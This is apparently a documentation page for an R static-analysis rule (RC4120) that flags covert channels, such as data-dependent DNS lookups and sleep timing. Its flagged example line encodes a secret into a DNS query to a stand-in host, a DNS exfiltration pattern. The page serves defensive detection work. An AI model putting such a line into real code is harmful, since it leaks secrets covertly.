# RC4120: Covert Channel

- **Rule:** `RC4120`
- **Slug:** `covert-channel-indicators`
- **CWE:** CWE-514
- **Severity:** note
- **Precision:** low
- **Languages:** r

## What it reports

Aggregate of covert-storage-channel (CWE-515) plus data-dependent DNS
lookups (nsl(), gethostbyname, dns.resolver, curl::nslookup with host
built from variable data) and data-dependent sleep timing
(Sys.sleep(bit * ...)). Checked here: r.

## Reported

```
curl::nslookup(paste0(secret_hex, ".x.example"))
```

## Not reported

```
curl::nslookup("api.example.org")
```

## Precision

This rule is a heuristic: it matches a pattern in one file (or names across files) and cannot see types, data flow or intent, so it will report some correct code and miss some defects. Treat a finding as a prompt for review.

## Suppress it

Put `rkanary: ignore RC4120` in a comment on the line, or on the line above.

